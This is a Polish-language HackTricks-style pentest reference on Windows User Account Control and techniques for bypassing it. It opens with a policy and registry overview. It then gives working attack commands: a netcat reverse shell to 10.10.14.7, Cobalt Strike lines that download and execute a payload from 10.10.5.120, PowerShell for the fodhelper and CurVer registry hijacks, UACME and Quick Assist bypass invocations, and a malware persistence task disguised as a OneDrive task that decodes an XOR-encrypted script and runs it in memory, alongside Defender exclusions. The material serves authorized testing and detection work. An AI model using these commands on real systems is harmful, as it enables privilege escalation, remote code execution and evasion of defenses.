# <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC — Kontrola konta użytkownika

{{#include ../../banners/hacktricks-training.md}}

## UAC

[Kontrola konta użytkownika (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) to funkcja, która wyświetla **monit o zgodę na wykonanie działań wymagających podwyższonych uprawnień**. Aplikacje mają różne poziomy `integrity`, a program o **wysokim poziomie** może wykonywać zadania, które **mogą potencjalnie naruszyć bezpieczeństwo systemu**. Gdy funkcja UAC jest włączona, aplikacje i zadania zawsze **działają w kontekście zabezpieczeń konta użytkownika bez uprawnień administratora** , chyba że administrator jawnie zezwoli tym aplikacjom lub zadaniom na uzyskanie dostępu do systemu na poziomie administratora. Jest to funkcja ułatwiająca pracę, która chroni administratorów przed niezamierzonymi zmianami, ale nie jest uznawana za granicę bezpieczeństwa.<sup>[[2]](#references)</sup>

Więcej informacji o poziomach integralności:


{{#ref}}
../windows-local-privilege-escalation/integrity-levels.md
{{#endref}}

Gdy funkcja UAC jest włączona, użytkownikowi będącemu administratorem są przydzielane 2 tokeny: token standardowego użytkownika, służący do wykonywania zwykłych czynności przy średnim poziomie integralności, oraz token z uprawnieniami administratora.

Na tej [stronie](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) szczegółowo omówiono działanie funkcji UAC, w tym proces logowania i środowisko użytkownika, oraz architekturę UAC.<sup>[[2]](#references)</sup> Administratorzy mogą używać zasad zabezpieczeń, aby skonfigurować działanie funkcji UAC zgodnie z potrzebami swojej organizacji lokalnie (za pomocą secpol.msc), albo skonfigurować je i wdrożyć za pomocą obiektów zasad grupy (GPO) w środowisku domeny Active Directory. Poszczególne ustawienia szczegółowo omówiono [tutaj](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings). Dla funkcji UAC można ustawić 10 zasad grupy. Poniższa tabela zawiera więcej informacji:

| Ustawienie zasad grupy                                                                                                                                                                                                                                                                                                                                                           | Klucz rejestru                | Ustawienie domyślne                                              |
| ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | --------------------------- | ------------------------------------------------------------ |
| [Kontrola konta użytkownika: tryb zatwierdzania przez administratora dla wbudowanego konta Administrator](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-admin-approval-mode-for-the-built-in-administrator-account)                                                                                                           | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\FilterAdministratorToken`   | `0` (Wyłączone)                                             |
| [Kontrola konta użytkownika: zachowanie monitu o podwyższenie uprawnień dla administratorów w trybie zatwierdzania przez administratora](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-administrators-in-admin-approval-mode)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` | `5` (Monit o zgodę w przypadku plików binarnych innych niż Windows na bezpiecznym pulpicie) |
| [Kontrola konta użytkownika: zachowanie monitu o podwyższenie uprawnień dla użytkowników standardowych](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-behavior-of-the-elevation-prompt-for-standard-users)                                                                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorUser`  | `1` (Monit o poświadczenia na bezpiecznym pulpicie)         |
| [Kontrola konta użytkownika: wykrywanie instalacji aplikacji i monit o podwyższenie uprawnień](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-detect-application-installations-and-prompt-for-elevation)                                                                                                 | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableInstallerDetection`   | `1` (Włączone; domyślnie wyłączone w wersji Enterprise)           |
| [Kontrola konta użytkownika: podwyższaj uprawnienia tylko plików wykonywalnych z podpisem i zweryfikowanych](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-executables-that-are-signed-and-validated)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ValidateAdminCodeSignatures` | `0` (Wyłączone)                                             |
| [Kontrola konta użytkownika: podwyższaj uprawnienia tylko aplikacji UIAccess zainstalowanych w bezpiecznych lokalizacjach](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-only-elevate-uiaccess-applications-that-are-installed-in-secure-locations)                                                             | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableSecureUIAPaths`       | `1` (Włączone)                                              |
| [Kontrola konta użytkownika: uruchamiaj wszystkich administratorów w trybie zatwierdzania przez administratora](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-run-all-administrators-in-admin-approval-mode)                                                                                                                            | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableLUA`                  | `1` (Włączone)                                              |
| [Kontrola konta użytkownika: zezwalaj aplikacjom UIAccess na żądanie podwyższenia uprawnień bez używania bezpiecznego pulpitu](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-allow-uiaccess-applications-to-prompt-for-elevation-without-using-the-secure-desktop)                                   | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableUIADesktopToggle`     | `0` (Wyłączone)                                             |
| [Kontrola konta użytkownika: przełączaj na bezpieczny pulpit podczas żądania podwyższenia uprawnień](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-switch-to-the-secure-desktop-when-prompting-for-elevation)                                                                               | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\PromptOnSecureDesktop`      | `1` (Włączone)                                              |
| [Kontrola konta użytkownika: wirtualizuj nieudane zapisy plików i rejestru w lokalizacjach poszczególnych użytkowników](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/user-account-control-security-policy-settings#user-account-control-virtualize-file-and-registry-write-failures-to-per-user-locations)                                                                     | `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\EnableVirtualization`       | `1` (Włączone)                                              |

### <span class="translation-source-anchor" id="policies-for-installing-software-on-windows"></span>Zasady instalowania oprogramowania w systemie Windows

**Lokalne zasady zabezpieczeń** (w większości systemów „secpol.msc”) są domyślnie skonfigurowane tak, aby **uniemożliwiać użytkownikom bez uprawnień administratora instalowanie oprogramowania**. Oznacza to, że nawet jeśli użytkownik bez uprawnień administratora może pobrać instalator oprogramowania, nie będzie mógł go uruchomić bez konta administratora.

### <span class="translation-source-anchor" id="registry-keys-to-force-uac-to-ask-for-elevation"></span>Klucze rejestru wymuszające żądanie podwyższenia uprawnień przez UAC

Jako użytkownik standardowy bez uprawnień administratora możesz dopilnować, aby konto „standardowe” **było proszone przez UAC o podanie poświadczeń** podczas próby wykonania określonych czynności. Wymagałoby to zmodyfikowania określonych **kluczy rejestru**, do czego potrzebne są uprawnienia administratora, chyba że istnieje **obejście UAC** albo atakujący jest już zalogowany jako administrator.

Nawet jeśli użytkownik należy do grupy **Administratorzy** , te zmiany wymuszają **ponowne podanie poświadczeń konta** w celu wykonania czynności administracyjnych.

**W praktyce jest to przydatne tylko wtedy, gdy masz już token z podwyższonymi uprawnieniami, możesz obejść UAC albo istnieje błędna konfiguracja umożliwiająca zmianę tych kluczy; w przeciwnym razie zapis do rejestru zostanie zablokowany.**

Klucze i wpisy rejestru, które należy zmienić, są następujące (w nawiasach podano ich wartości domyślne):

- `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System`:
  - `ConsentPromptBehaviorUser` = 1 (3)
  - `ConsentPromptBehaviorAdmin` = 1 (5)
  - `PromptOnSecureDesktop` = 1 (1)

Można to również zrobić ręcznie za pomocą narzędzia Lokalne zasady zabezpieczeń. Po wprowadzeniu zmian wykonanie operacji administracyjnych powoduje wyświetlenie monitu o ponowne podanie poświadczeń.

### <span class="translation-source-anchor" id="note"></span>Uwaga

**Kontrola konta użytkownika nie jest granicą zabezpieczeń.** Dlatego użytkownicy standardowi nie mogą opuścić swoich kont i uzyskać uprawnień administratora bez wykorzystania luki umożliwiającej lokalne podniesienie uprawnień.

### <span class="translation-source-anchor" id="ask-for-full-computer-access-to-a-user"></span>Poproś użytkownika o „pełny dostęp do komputera”

```powershell
hostname | Set-Clipboard
Enable-PSRemoting -SkipNetworkProfileCheck -Force

cd C:\Users\hacedorderanas\Desktop
New-PSSession -Name "Case ID: 1527846" -ComputerName hostname
Enter-PSSession -ComputerName hostname
```

### <span class="translation-source-anchor" id="uac-privileges"></span>Uprawnienia UAC

- Tryb chroniony programu Internet Explorer używa kontroli integralności, aby uniemożliwić procesom o wysokim poziomie integralności (takim jak przeglądarki internetowe) dostęp do danych o niskim poziomie integralności (takich jak folder tymczasowych plików internetowych). Osiąga się to, uruchamiając przeglądarkę z tokenem o niskim poziomie integralności. Gdy przeglądarka próbuje uzyskać dostęp do danych przechowywanych w strefie o niskim poziomie integralności, system operacyjny sprawdza poziom integralności procesu i odpowiednio zezwala na dostęp. Ta funkcja pomaga zapobiegać uzyskiwaniu przez ataki zdalnego wykonania kodu dostępu do poufnych danych w systemie.
- Gdy użytkownik loguje się w systemie Windows, system tworzy token dostępu zawierający listę uprawnień użytkownika. Uprawnienia definiuje się jako połączenie praw i możliwości użytkownika. Token zawiera również listę poświadczeń użytkownika, które służą do uwierzytelniania go na komputerze oraz w zasobach sieciowych.

### <span class="translation-source-anchor" id="autoadminlogon"></span>Automatyczne logowanie administratora

Aby skonfigurować system Windows tak, by podczas uruchamiania automatycznie logował określonego użytkownika, ustaw **klucz rejestru `AutoAdminLogon`**. Jest to przydatne w środowiskach z kioskami lub do celów testowych. Używaj tej funkcji tylko w zabezpieczonych systemach, ponieważ hasło jest widoczne w rejestrze.

Ustaw poniższe klucze za pomocą Edytora rejestru lub polecenia `reg add`:

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`:
  - `AutoAdminLogon` = 1
  - `DefaultUsername` = nazwa użytkownika
  - `DefaultPassword` = hasło

Aby przywrócić normalne logowanie, ustaw `AutoAdminLogon` na 0.

## <span class="translation-source-anchor" id="uac-bypass"></span>Obejście UAC

> [!TIP]
> Pamiętaj, że jeśli masz graficzny dostęp do komputera ofiary, obejście UAC jest proste — gdy pojawi się monit UAC, wystarczy kliknąć „Tak”.

Obejście UAC jest potrzebne w następującej sytuacji: **UAC jest włączone, proces działa w kontekście o średnim poziomie integralności, a użytkownik należy do grupy administratorów**.

Należy pamiętać, że **obejście UAC jest znacznie trudniejsze, gdy ustawiono najwyższy poziom zabezpieczeń (Zawsze powiadamiaj), niż gdy ustawiono dowolny z pozostałych poziomów (Domyślny).**

### <span class="translation-source-anchor" id="fast-triage-from-a-medium-integrity-shell"></span>Szybka analiza z powłoki o średnim poziomie integralności

Zanim spróbujesz obejścia, upewnij się, że sytuacja jest odpowiednia, i dopasuj kompilację systemu do znanych działających metod:

```powershell
whoami /groups
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v ConsentPromptBehaviorAdmin
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v PromptOnSecureDesktop
powershell -c "Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion' | select ProductName,DisplayVersion,CurrentBuild,UBR"
schtasks /Query /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
```

Praktyczne uwagi:
- Jeśli `EnableLUA=0`, obejście nie jest potrzebne: każdy token administratora może bezpośrednio zażądać wysokiego poziomu integralności.
- `ConsentPromptBehaviorAdmin=2` lub `5` to typowy scenariusz dla metod automatycznego podwyższania uprawnień lub obejść opartych na COM.
- Ustawienie `Always Notify` podnosi poprzeczkę, ale nadal należy przetestować konkretną kompilację, zamiast zakładać, że próba się nie powiedzie: UACME nadal śledzi niektóre metody zgodne z ustawieniem `AlwaysNotify compatible` w nowoczesnych kompilacjach systemu Windows.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="uac-disabled"></span>UAC wyłączone

Jeśli funkcja UAC jest już wyłączona (`ConsentPromptBehaviorAdmin` ma wartość **`0`**), możesz **uruchomić powłokę zwrotną z uprawnieniami administratora** (wysoki poziom integralności), używając na przykład:

```bash
#Put your reverse shell instead of "calc.exe"
Start-Process powershell -Verb runAs "calc.exe"
Start-Process powershell -Verb runAs "C:\Windows\Temp\nc.exe -e powershell 10.10.14.7 4444"
```

#### <span class="translation-source-anchor" id="uac-bypass-with-token-duplication"></span>Obejście UAC przez duplikację tokenu

- [https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/](https://ijustwannared.team/2017/11/05/uac-bypass-with-token-duplication/)
- [https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html](https://www.tiraniddo.dev/2018/10/farewell-to-token-stealing-uac-bypass.html)

### <span class="translation-source-anchor" id="local-rpc--reusable-debug-object"></span>Lokalne RPC + ponownie używany obiekt debugowania

Interfejs lokalnego RPC AppInfo `201ef99a-7fa0-444c-9399-19ba84f12a1a` może utworzyć proces z włączonym debugowaniem. Procesy utworzone w trybie debugowania na tym samym wątku współdzielą jego obiekt debugowania; zdarzenie debugowania związane z utworzeniem procesu zawiera uchwyt procesu z pełnym dostępem, nawet jeśli wynik RPC zapewnia jedynie ograniczony dostęp. Dzięki temu ponowne użycie obiektu debugowania staje się techniką obejścia UAC dla użytkownika o średnim poziomie integralności należącego do grupy Administratorzy.<sup>[[11]](#references)[[12]](#references)</sup>

Praktyczny łańcuch działań wygląda następująco:<sup>[[11]](#references)[[12]](#references)</sup>

1. Wywołaj metodę lokalnego RPC (bezpośrednio lub przez `NdrAsyncClientCall`), aby utworzyć niepodniesiony proces ofiarny z włączonym debugowaniem.
2. Pobierz `ProcessDebugObjectHandle` za pomocą `NtQueryInformationProcess`, odłącz go przy użyciu `NtRemoveProcessDebug`, zachowaj obiekt i zakończ proces ofiarny.
3. Użyj tego samego interfejsu RPC, aby utworzyć zaufany, automatycznie podnoszony proces, a następnie powiąż zapisany obiekt z wywołującym wątkiem za pomocą `DbgUiSetThreadDebugObject`.
4. Wywołaj `WaitForDebugEvent` i pobierz uchwyt procesu ze zdarzenia `CREATE_PROCESS_DEBUG_EVENT`; zduplikuj go za pomocą `NtDuplicateObject`, zanim wznowisz działanie.
5. Przekaż zduplikowany uchwyt do `UpdateProcThreadAttribute(PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, ...)` i uruchom ładunek, używając rozszerzonej struktury informacji startowych. Pozwala to zarówno ponownie wykorzystać kontekst podniesionego procesu, jak i zapewnić procesowi potomnemu wiarygodnie wyglądającą relację z procesem nadrzędnym.

Szukaj krótkiej sekwencji, a nie tylko automatycznie podnoszonego pliku binarnego: tworzenie procesu przez lokalne RPC AppInfo, zapytania o `ProcessDebugObjectHandle`, odłączanie i ponowne dołączanie debugera, natychmiastowe zdarzenie debugowania utworzenia procesu, duplikowanie uchwytu, oraz procesu potomnego, którego zarejestrowany proces nadrzędny nie odpowiada procesowi, który wykonał funkcje tworzące.<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="very-basic-uac-bypass-full-file-system-access"></span>**Bardzo** podstawowe „obejście” UAC (pełny dostęp do systemu plików)

Jeśli masz powłokę użytkownika należącego do grupy Administratorzy, możesz **zamontować udział C$** przez SMB (system plików) lokalnie jako nowy dysk, uzyskując **dostęp do całej zawartości systemu plików** (nawet do folderu domowego administratora).

> [!WARNING]
> **Wygląda na to, że ta sztuczka już nie działa**

```bash
net use Z: \\127.0.0.1\c$
cd C$

#Or you could just access it:
dir \\127.0.0.1\c$\Users\Administrator\Desktop
```

### <span class="translation-source-anchor" id="uac-bypass-with-cobalt-strike"></span>Obejście UAC za pomocą Cobalt Strike

Techniki Cobalt Strike działają tylko wtedy, gdy UAC nie jest ustawione na maksymalny poziom zabezpieczeń

```bash
# UAC bypass via token duplication
elevate uac-token-duplication [listener_name]
# UAC bypass via service
elevate svc-exe [listener_name]

# Bypass UAC with Token Duplication
runasadmin uac-token-duplication powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
# Bypass UAC with CMSTPLUA COM interface
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"
```

**Empire** i **Metasploit** również zawierają kilka modułów do **obchodzenia** **UAC**.

### <span class="translation-source-anchor" id="elevated-com-interfaces-icmluautil--cmstplua"></span>Podniesione uprawnienia interfejsów COM (`ICMLuaUtil` / `CMSTPLUA`)

Obiekty COM z automatycznym podnoszeniem uprawnień nadal stanowią praktyczny wektor ataku na UAC w nowszych kompilacjach. UACME nadal oznacza `ICMLuaUtil` jako działający w aktualnych gałęziach systemu Windows, a narzędzia ofensywne wciąż dostosowują `CMSTPLUA`, łącząc interaktywny proces pulpitu, wykonanie 64-bitowe, a czasem podszywanie się pod PEB/proces przed wywołaniem monikera COM Elevation.<sup>[[3]](#references)</sup>

Praktyczne wskazówki:
- Preferuj proces **64-bitowy** w **sesji interaktywnej** użytkownika (zwykle `explorer.exe` lub proces potomny).
- Jeśli surowa powłoka zawiedzie, ponów próbę z poziomu implementacji BOF / UACME, zamiast używać naiwnej nakładki `CreateProcess`.
- Zakładaj, że proces potomny zostanie uruchomiony jako **oddzielny proces z podwyższonymi uprawnieniami**; wiele BOF-ów nie podnosi uprawnień bieżącego beacona w miejscu.

### KRBUACBypass

Dokumentacja i narzędzie w [https://github.com/wh0amitz/KRBUACBypass](https://github.com/wh0amitz/KRBUACBypass)

### <span class="translation-source-anchor" id="uac-bypass-exploits"></span>Obejścia UAC

[**UACME**](https://github.com/hfiref0x/UACME) to zbiór technik omijania UAC. Skompiluj go w Visual Studio lub za pomocą MSBuild; kompilacja tworzy kilka plików wykonywalnych (na przykład `Source\Akagi\output\x64\Debug\Akagi.exe`), więc wybierz metodę odpowiednią dla kompilacji systemu docelowego.<sup>[[3]](#references)</sup>\
Uwaga: niektóre metody obejścia uruchamiają widoczne programy lub monity, które mogą zaalarmować użytkownika.<sup>[[3]](#references)</sup>

UACME podaje **wersję kompilacji, od której każda technika zaczęła działać**.<sup>[[3]](#references)</sup> Możesz wyszukać technikę działającą w Twoich wersjach:

```powershell
PS C:\> [environment]::OSVersion.Version

Major  Minor  Build  Revision
-----  -----  -----  --------
10     0      14393  0
```

Na tej stronie [stronie](https://en.wikipedia.org/wiki/Windows_10_version_history) możesz też uzyskać wersję wydania systemu Windows `1607` na podstawie numeru kompilacji.

Praktyczny sposób postępowania to najpierw **ustalić kompilację systemu**, a dopiero potem zastosować pasującą metodę:

```cmd
python main.py --scan uac
Akagi64.exe 33 C:\Windows\System32\cmd.exe
```

- `WinPwnage` szybko porównuje lokalną kompilację ze znanymi metodami UAC, co przydaje się do szybkiego odrzucania nieaktualnych PoC.<sup>[[4]](#references)</sup>
- `UACME` nadal pozostaje najlepszym publicznym katalogiem do dopasowywania metody obejścia do konkretnej kompilacji. W wersji 3.7.1 dodano metody 83–85, a w poprzednim wydaniu ponownie przetestowano istniejące metody w systemie **Windows 11 25H2**; sprawdź ponownie tabelę metod i informacje o wydaniu, zamiast zakładać, że stary PoC nadal działa bez zmian.<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="always-notify-capable-wnfuiaccess-chains-uacme-371"></span>Łańcuchy WNF/UIAccess działające przy ustawieniu Always Notify (UACME 3.7.1)

Ustawienie `Always Notify` nie eliminuje wszystkich metod omijania UAC. UACME 3.7.1 implementuje trzy nowe metody x64 łączące kontrolowany przez użytkownika stan środowiska/protokołu z działaniem podwyższonego zadania zaplanowanego lub UIAccess, i oznacza je wszystkie jako `AlwaysNotify compatible`:<sup>[[3]](#references)[[9]](#references)</sup>

- **83 — UnifiedConsent:** przekieruj `SystemRoot`, aby wyzwalany przez WNF `\Microsoft\Windows\ConsentUX\UnifiedConsent\UnifiedConsentSyncTask` spowodował, że uruchomiony z podwyższonymi uprawnieniami `taskhostw.exe` załaduje bocznie `unifiedconsent.dll`. UACME śledzi tę metodę od kompilacji 19041 systemu Windows 10.
- **84 — TabTip:** zastosuj ten sam mechanizm zmiennej środowiskowej wobec UIAccess `TabTip.exe`, który w zależności od kompilacji ładuje `windows.storage.dll`, `ApplicationTargetedFeatureDatabase.dll` lub `rsaenh.dll`, a następnie przejdź do działania z kontekstu UIAccess o wysokim poziomie integralności. UACME śledzi tę metodę od Windows 8.1 / Server 2016.
- **85 — Narrator:** przejmij protokół `feedback-hub` przypisany do użytkownika, steruj Narratorem za pomocą `Alt+CapsLock+F`, a następnie uruchom zapisywalną kopię `osk.exe`, która załaduje bocznie `OskSupport.dll`. Wymaga to interaktywnego pulpitu; UACME śledzi tę metodę od Windows 10 1809 / Server 2019.

Po zbudowaniu jednostek ładunku i Akagi zgodnie z dokumentacją UACME wywołaj odpowiednią metodę, podając jej numer (opcjonalne polecenie domyślnie ma wartość `cmd.exe`):

```cmd
Akagi64.exe 83 C:\Windows\System32\cmd.exe
Akagi64.exe 84 C:\Windows\System32\cmd.exe
Akagi64.exe 85 C:\Windows\System32\cmd.exe
```

Metody 84 i 85 zależą od UIAccess i interakcji z pulpitem, więc nie oczekuj, że będą działać bez zmian w sesji 0 lub w nieinteraktywnej powłoce usługi. Wszystkie trzy manipulują stanem środowiska/protokołu i umieszczają pliki DLL; sprawdź implementację i usuń te artefakty po testach.<sup>[[3]](#references)[[9]](#references)</sup>

### <span class="translation-source-anchor" id="quick-assist-webview2-loader-override-always-notify"></span>Nadpisanie programu ładującego WebView2 w Quick Assist (Zawsze powiadamiaj)

W klasycznym UAC podpisany plik `QuickAssist.exe` z UIAccess może uruchomić się bez monitu o zgodę nawet przy ustawieniu **Zawsze powiadamiaj**. Program ładujący WebView2 akceptuje nadpisanie `HKCU\Software\Policies\Microsoft\Edge\WebView2\BrowserExecutableFolder` dla bieżącego użytkownika — wartość ciągu `QuickAssist.exe` wskazującą wybrany folder. Jeśli ten folder zawiera bibliotekę DLL atakującego w lokalizacji `EBWebView\x64\EmbeddedBrowserWebView.dll` (lub `x86` w kompilacji 32-bitowej), biblioteka zostanie załadowana w procesie UIAccess o wysokim poziomie integralności. To **jeszcze nie jest token administratora**: aby uzyskać uprawnienia administratora, przejdź do istniejącego procesu o wysokim poziomie integralności z oknem na tym samym pulpicie albo uruchom dostępne zadanie z podwyższonymi uprawnieniami, które taki proces utworzy, korzystając z [procedury przechwycenia okna UIAccess i uzyskania uchwytu procesu](../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md#why-uiaccess-enables-an-admin-protection-escape).<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup>

Oryginalny PoC umieszcza w pakiecie bibliotekę DLL WebView2 i zasób wersji, zapisuje tymczasowe nadpisanie, uruchamia `ms-quick-assist:`, a następnie usuwa utworzone pliki. Skompiluj PoC i przykładową bibliotekę DLL, a następnie przetestuj je w interaktywnej sesji klienta z zainstalowanymi programami Quick Assist i WebView2; metoda **81** w UACME stanowi inną implementację. Nie zakładaj, że to działa w obecnych kompilacjach funkcji **Ochrona administratora** : firma Microsoft zmieniła sposób uruchamiania UIAccess, tak aby używał filtrowanego tokenu administratora w tle, usuwając warunek wstępny dotyczący współdzielonego profilu użytkownika dla tego nadpisania programu ładującego.<sup>[[17]](#references)[[3]](#references)[[19]](#references)</sup>

```cmd
QuickAssist_UAC_Bypass.exe OskSupport.dll
```

### <span class="translation-source-anchor" id="uac-bypass--fodhelperexe-registry-hijack"></span>Obejście UAC – fodhelper.exe (przejęcie klucza rejestru)

Zaufany plik binarny `fodhelper.exe` jest automatycznie uruchamiany z podwyższonymi uprawnieniami w nowoczesnych wersjach systemu Windows. Po uruchomieniu odczytuje poniższą ścieżkę rejestru dla bieżącego użytkownika, nie weryfikując czasownika `DelegateExecute`. Umieszczenie tam polecenia pozwala procesowi o średnim poziomie integralności (użytkownik należy do grupy Administratorzy) uruchomić proces o wysokim poziomie integralności bez monitu UAC.

Ścieżka rejestru odczytywana przez fodhelper:
```text
HKCU\Software\Classes\ms-settings\Shell\Open\command
```

<details>
<summary>Kroki w PowerShellu (ustaw ładunek, a następnie wyzwól)</summary>

```powershell
# Optional: from a 32-bit shell on 64-bit Windows, spawn a 64-bit PowerShell for stability
C:\\Windows\\sysnative\\WindowsPowerShell\\v1.0\\powershell -nop -w hidden -c "$PSVersionTable.PSEdition"

# 1) Create the vulnerable key and values
New-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force | Out-Null

# 2) Set default command to your payload (example: reverse shell or cmd)
# Replace <BASE64_PS> with your base64-encoded PowerShell (or any command)
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "powershell -ExecutionPolicy Bypass -WindowStyle Hidden -e <BASE64_PS>" -Force

# 3) Trigger auto-elevation
Start-Process -FilePath "C:\\Windows\\System32\\fodhelper.exe"

# 4) (Recommended) Cleanup
Remove-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open" -Recurse -Force
```

</details>
Notes:
- Działa, gdy bieżący użytkownik należy do grupy Administratorzy, a poziom UAC jest domyślny/łagodny (nie ustawiono opcji „Zawsze powiadamiaj” z dodatkowymi ograniczeniami).
- Użyj ścieżki `sysnative`, aby uruchomić 64-bitowy PowerShell z procesu 32-bitowego w 64-bitowym systemie Windows.
- Ładunkiem może być dowolne polecenie (PowerShell, cmd lub ścieżka do pliku EXE). Dla zachowania dyskrecji unikaj interfejsów wyświetlających monity.

#### <span class="translation-source-anchor" id="computerdefaultsexe-trigger-for-the-same-ms-settings-handler"></span>Wyzwalanie `ComputerDefaults.exe` dla tego samego programu obsługi `ms-settings`

`ComputerDefaults.exe` używa tego samego skojarzenia `ms-settings\Shell\Open\command` dla bieżącego użytkownika co `fodhelper.exe`.<sup>[[13]](#references)[[14]](#references)</sup> Po ustawieniu powyżej domyślnego polecenia i pustej wartości `DelegateExecute` użyj `Start-Process "$env:WINDIR\System32\ComputerDefaults.exe"` jako alternatywnego wyzwalacza; nie powtarzaj konfiguracji rejestru.<sup>[[13]](#references)[[14]](#references)</sup> Nadal obowiązują warunki wstępne dotyczące administratora o średnim poziomie integralności i zasad UAC opisane powyżej w uwagach dotyczących `fodhelper.exe`.<sup>[[2]](#references)[[3]](#references)</sup> UACME kataloguje ten wyzwalacz od wersji Windows 10 RS4 (kompilacja 17134), dlatego sprawdź go na docelowej kompilacji.<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="curverextension-hijack-variant-hkcu-only"></span>Wariant przejęcia CurVer/rozszerzenia (tylko HKCU)

Najnowsze próbki nadużywające `fodhelper.exe` omijają `DelegateExecute` i zamiast tego **przekierowują identyfikator ProgID `ms-settings`** za pomocą wartości `CurVer` dla bieżącego użytkownika. Plik binarny uruchamiany automatycznie z podwyższonymi uprawnieniami nadal wyszukuje program obsługi w `HKCU`, więc do umieszczenia kluczy nie są potrzebne uprawnienia administratora:<sup>[[5]](#references)</sup>

```powershell
# Point ms-settings to a custom extension (.thm) and map that extension to our payload
New-Item -Path "HKCU:\Software\Classes\.thm\Shell\Open" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\.thm\Shell\Open\command" -Name "(default)" -Value "C:\\ProgramData\\rKXujm.exe" -Force | Out-Null
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings" -Name "CurVer" -Value ".thm" -Force

Start-Process "C:\\Windows\\System32\\fodhelper.exe"   # auto-elevates and runs rKXujm.exe
```

Po uzyskaniu podwyższonych uprawnień złośliwe oprogramowanie często **wyłącza przyszłe monity** , ustawiając `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` na `0`, a następnie stosuje dodatkowe techniki unikania obrony (np. `Add-MpPreference -ExclusionPath C:\ProgramData`) i odtwarza mechanizmy utrwalania, aby działać z wysokim poziomem integralności. Typowe zadanie utrwalające zapisuje na dysku **zaszyfrowany operacją XOR skrypt PowerShell** , a następnie co godzinę dekoduje go i wykonuje w pamięci:<sup>[[5]](#references)</sup>

```powershell
schtasks /create /sc hourly /tn "OneDrive Startup Task" /rl highest /tr "cmd /c powershell -w hidden $d=[IO.File]::ReadAllBytes('C:\ProgramData\VljE\zVJs.ps1');$k=[Text.Encoding]::UTF8.GetBytes('Q');for($i=0;$i -lt $d.Length;$i++){$d[$i]=$d[$i]-bxor$k[$i%$k.Length]};iex ([Text.Encoding]::UTF8.GetString($d))"
```

Ten wariant nadal usuwa plik-droppera i pozostawia tylko przygotowane ładunki, przez co wykrywanie opiera się na monitorowaniu **przejęcia `CurVer`**, manipulacji wartością `ConsentPromptBehaviorAdmin`, tworzenia wykluczeń w Defenderze lub zadań harmonogramu, które odszyfrowują PowerShell w pamięci.<sup>[[5]](#references)</sup>

